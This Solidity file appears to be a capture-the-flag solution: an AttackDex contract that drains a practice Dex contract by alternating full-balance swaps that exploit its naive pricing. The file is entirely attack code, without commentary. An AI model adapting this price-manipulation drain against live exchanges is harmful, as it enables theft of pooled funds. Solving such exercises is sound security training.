//SPDX-License-Identifier: MIT

pragma solidity ^0.8.0;

import {Dex} from "./Dex.sol";
import {SwappableToken} from "./Dex.sol";

contract AttackDex {
    SwappableToken _token1;
    SwappableToken _token2;
    Dex _dex;

    constructor(SwappableToken token1, SwappableToken token2, Dex dex) {
        _token1 = token1;
        _token2 = token2;
        _dex = dex;
    }

    function attack() external {
        _dex.approve(address(_dex), 100);
        while ((_token1.balanceOf(address(_dex)) > 0) && (_token2.balanceOf(address(_dex)) > 0)) {
            uint256 amount = amount_to();
            _dex.swap(address(_token1), address(_token2), amount);
            amount = amount_to();
            _dex.swap(address(_token2), address(_token1), amount);
        }
    }

    function amount_to() public view returns (uint256) {
        if (
            (_token1.balanceOf(address(this)) == 10
                    || _token1.balanceOf(address(this)) > _token2.balanceOf(address(this)))
                && (_token1.balanceOf(address(this)) < _token1.balanceOf(address(_dex)))
        ) {
            return _token1.balanceOf(address(this));
        } else if (
            (_token2.balanceOf(address(this)) == 10
                    || _token2.balanceOf(address(this)) > _token1.balanceOf(address(this)))
                && (_token2.balanceOf(address(this)) < _token2.balanceOf(address(_dex)))
        ) {
            return _token2.balanceOf(address(this));
        } else {
            return
                (_token1.balanceOf(address(_dex)) * _token2.balanceOf(address(_dex)))
                    / (_token1.balanceOf(address(_dex)));
        }
    }
}
